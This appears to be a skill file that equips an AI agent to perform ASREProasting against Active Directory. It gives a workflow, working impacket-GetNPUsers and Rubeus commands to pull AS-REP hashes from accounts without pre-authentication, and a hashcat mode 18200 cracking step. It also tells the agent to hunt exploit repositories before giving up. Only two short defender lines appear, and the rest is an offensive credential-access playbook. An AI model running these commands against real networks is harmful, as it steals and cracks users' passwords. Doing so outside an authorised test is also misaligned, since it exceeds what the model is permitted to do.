---
name: offensive-asreproasting
description: "ASREProasting for Active Directory users with DONT_REQUIRE_PREAUTH: request AS-REP without password, crack offline (hashcat 18200), spray pre-auth disabled accounts. Use during unauth/userland AD credential access. Tools: GetNPUsers, Rubeus asreproast. Trigger: ASREPRoast, preauth not required, UF_DONT_REQUIRE_PREAUTH."
---

# ASREProasting

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

Users without Kerberos pre-authentication return encryptable AS-REP material — crack offline without knowing the password first.

## Quick Workflow

1. Find `userAccountControl` with DONT_REQUIRE_PREAUTH (BloodHound / LDAP)
2. Request AS-REP (null session user list or authenticated)
3. Crack hashcat mode `18200`
4. Validate login; disable preauth only if engagement allows persistence testing

---

## Exploitation

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip 10.0.0.1 -no-pass
impacket-GetNPUsers corp.local/user:pass -request -dc-ip 10.0.0.1
hashcat -m 18200 asrep.txt rockyou.txt
```

```powershell
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
```

---

## Detection / Defender View

- Require pre-auth everywhere; alert on AS-REP without preauth
- Hunt cracked-password logons from unusual sources after AS-REP volume

---

## Engagement Cheatsheet

```text
1) Enum preauth-not-required users
2) GetNPUsers / Rubeus asreproast
3) hashcat -m 18200
```

## Key References

- HackTricks: `windows-hardening/active-directory-methodology/`
- Related: `offensive-active-directory` (index), sibling AD skills
- HT: `asreproast.md`
